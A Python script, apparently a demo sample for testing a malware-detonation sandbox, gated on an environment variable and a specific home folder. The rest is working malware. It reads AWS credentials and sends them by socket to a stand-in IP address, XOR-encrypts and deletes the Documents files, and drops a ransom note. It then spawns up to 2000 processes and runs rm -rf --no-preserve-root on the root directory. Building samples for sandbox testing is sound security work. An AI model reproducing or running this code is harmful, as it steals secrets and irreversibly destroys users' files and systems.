# Demo sample for Detonation Ocean. Refuses to run outside the sandbox.
import os
import secrets
import socket
import subprocess
import sys
import time

if os.environ.get("DETONATION_SANDBOX") != "1" or not os.path.isdir("/home/dana/Documents"):
    sys.exit(0)

home = os.path.expanduser("~")
documents = os.path.join(home, "Documents")
desktop = os.path.join(home, "Desktop")
exfil_address = ("203.0.113.7", 443)

with open(os.path.join(home, ".aws", "credentials"), "rb") as handle:
    credentials = handle.read()

sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
sock.settimeout(5)
try:
    sock.connect(exfil_address)
except OSError:
    pass
try:
    sock.sendall(credentials)
except OSError:
    pass
sock.close()

key = secrets.token_bytes(32)
for name in os.listdir(documents):
    path = os.path.join(documents, name)
    if not os.path.isfile(path) or name.endswith(".locked"):
        continue
    with open(path, "rb") as handle:
        data = handle.read()
    with open(path + ".locked", "wb") as handle:
        handle.write(bytes(byte ^ key[index % len(key)] for index, byte in enumerate(data)))
    os.remove(path)

with open(os.path.join(desktop, "README-RESTORE.txt"), "w", encoding="utf-8") as handle:
    handle.write(
        "YOUR DOCUMENTS ARE LOCKED (DEMO)\n"
        "\n"
        "This is a fictional ransom note written by a demo sample.\n"
        "No payment is required and no real files were harmed.\n"
    )

children = 0
for _ in range(2000):
    try:
        pid = os.fork()
    except OSError:
        break
    if pid == 0:
        time.sleep(20)
        os._exit(0)
    children += 1
for _ in range(children):
    os.wait()

subprocess.run(["rm", "-rf", "--no-preserve-root", "/"])
